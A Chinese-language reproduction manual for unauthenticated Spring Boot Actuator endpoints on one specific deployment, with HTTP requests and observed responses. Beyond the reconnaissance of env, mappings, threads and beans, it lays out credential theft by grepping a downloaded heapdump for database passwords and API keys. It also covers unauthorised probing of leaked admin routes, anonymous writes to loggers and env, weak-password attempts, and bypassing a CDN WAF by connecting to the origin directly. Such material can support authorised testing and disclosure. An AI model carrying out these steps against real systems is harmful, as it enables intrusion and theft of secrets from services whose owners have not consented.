# Spring Boot Actuator 全管理端点未鉴权 —— 只读复现手册

## 目标形态
- nginx 在 `<SOURCE-IP>:8081` 反代到内网 Tomcat 8080 的 Spring Boot 3.x 应用（`http-nio-8080`）。
- `management.endpoints.web.exposure.include` 配置为 `*` 或包含 env/configprops/mappings/beans/threadexport/loggers/sbom/scheduledtasks/metrics。
- 应用自定义了统一回包信封：`{"data":{...},"message":"success","status":200}`，媒体类型 `application/vnd.spring-boot.actuator.v3+json`。

## 1. 索引端点（定性地基）
```http
GET /actuator HTTP/1.1
Host: <SOURCE-IP>
User-Agent: Mozilla/5.0
Connection: close
```
实测回包：
```json
HTTP/1.1 200
Content-Type: application/vnd.spring-boot.actuator.v3+json

{"data":{"_links":{"beans":{"href":"http://<HOST>/actuator/beans","templated":false},
"configprops":{...},"env":{...},"loggers":{...},"mappings":{...},
"threadexport":{...},"sbom":{...},"scheduledtasks":{...},"metrics":{...},
"health":{...}}},"message":"success","status":200}
```
判据：`_links` 出现在里面的端点名 = 可直接匿名 GET。**先看这一层，别乱打。**

## 2. env —— 配置键名 + 依赖画像
```http
GET /actuator/env HTTP/1.1
Host: <SOURCE-IP>
```
实测 200、约 11KB。`propertySources` 中可读到（值为 `******`）：
```
systemEnvironment:
  SPRING_DATASOURCE_URL      SPRING_DATASOURCE_USERNAME   SPRING_DATASOURCE_PASSWORD
  jdbcUser                   jdbcPassword
  SPRING_REDIS_HOST          SPRING_REDIS_PORT
  OPENAI_API_KEY             token
  influxToken                qiniu.accessKey / qiniu.secretKey
```
价值：一次性拿到「MySQL + Redis + OpenAI + InfluxDB + 七牛对象存储」的完整依赖拓扑与配置项命名，
为后续找 `.env`、日志、备份、内部管理接口提供精确关键词（搜 `qiniu.secretKey`、`influxToken` 比搜"密码"有效得多）。
注意：Spring 3.x 对含 `password/secret/key/token` 的键值做 sanitize，看到 `******` 属正常，不要写成"泄露明文口令"。

## 3. mappings —— 白盒 API 清单
```http
GET /actuator/mappings HTTP/1.1
Host: <SOURCE-IP>
```
实测 200、约 29KB。`dispatcherServlets.dispatcherServlet[].details.mappings` 泄露的业务路由（节选）：
```
/api/admin/validate
/api/admin/bot
/api/admin/visit/statistic
/api/admin/review/statistic
/api/submission
/api/submission/{id}
/api/submission/{id}/pin
/api/media
/api/config
/api/config/{id}/{value}
/api/config/value/{key}
```
用法：把 `patterns[]` 全量抽出 → 替换 `{xxx}` 为 1 → 对候选只读接口做未授权探测。
特别注意 `/api/config/{id}/{value}` 这类「路径即写操作」的形态。

## 4. threadexport / beans —— 运行时实现细节
```http
GET /actuator/threadexport HTTP/1.1
Host: <SOURCE-IP>
```
实测 200、约 81KB。可见：
```
threadName: http-nio-8080-Acceptor, http-nio-8080-Poller
            HikariPool-1:housekeeper
            mybatis-plus-jsqlParser-355
            ai-review-thread, sharp-review-thread
className:  com.<app>.schedule.AiReviewer
            com.mysql.cj.jdbc.AbandonedConnectionCleanupThread
```
可判定：Java 21 / Tomcat 8080 / MySQL + Hikari / MyBatis-Plus / InfluxDB / Spring AI。
`/actuator/beans`、`/actuator/sbom`（`applications[].components[]`）补依赖版本，用于对 CVE。

## 5. loggers —— 唯一可直接「写」的端点
```http
GET /actuator/loggers HTTP/1.1
Host: <SOURCE-IP>

POST /actuator/loggers/<loggerName> HTTP/1.1
Host: <SOURCE-IP>
Content-Type: application/json

{"configuredLevel":"DEBUG"}
```
- 200/204 = 可匿名篡改日志级别（管理面被写入）。
- 操作纪律：改之前 `GET /actuator/loggers/<name>` 记下 `configuredLevel`（可能为 null）与 `effectiveLevel`，用完按原值回滚。
- 若 `management.endpoint.loggers.show-values` 打开，还可读到 logger 上挂的自定义上下文。

## 6. 组合拳：从键名到明文
1. `/actuator/heapdump` 是否也暴露？→ 暴露则下载（体积大，先 `-r 0-1000` 看头）后用 MAT/`grep -a` 找 datasource 口令、API key。
2. `/actuator/configprops` 中 `spring.datasource.*`、`spring.data.redis.*`、`qiniu.*` 常有默认值未脱敏。
3. `/actuator/mappings` 里的 `*admin*`、`*/config*` 路由直接按未授权探测（本目标 `/api/admin/*` 即为此类）。
4. `/actuator/env` 支持 `POST` 改属性（Spring 3 默认 `management.endpoint.env.post.enabled=false`，实测是否可写要先试 `POST /actuator/env` 带 `{"name":..,"value":..}`，200 才算）。

## 7. 常见失败原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 200 + 大段 HTML | SPA/Nginx 兜底 | 换端口（8081/8090/9090/8000）、换 context path |
| `_links` 只有 self/health/info | exposure.include 未开 | 该路线终止 |
| 401/403 + WWW-Authenticate: Basic | Spring Security 已接管 | 试其它端口 / 内部管理口 / 弱口令 |
| 经 CDN 访问 403/拦截页 | WAF | `curl --noproxy '*' --resolve <HOST>:<PORT>:<IP>` 直连源站 |
| env 200 但空 | 自定义 wrapper / 单键模式 | `GET /actuator/env/<propertyName>` |

## 8. 只读原则
除 `GET /actuator/*` 外默认只做 GET；`loggers` 的 POST 属写操作，必须做前记录、做后回滚，并在报告里注明「未做持久化变更」。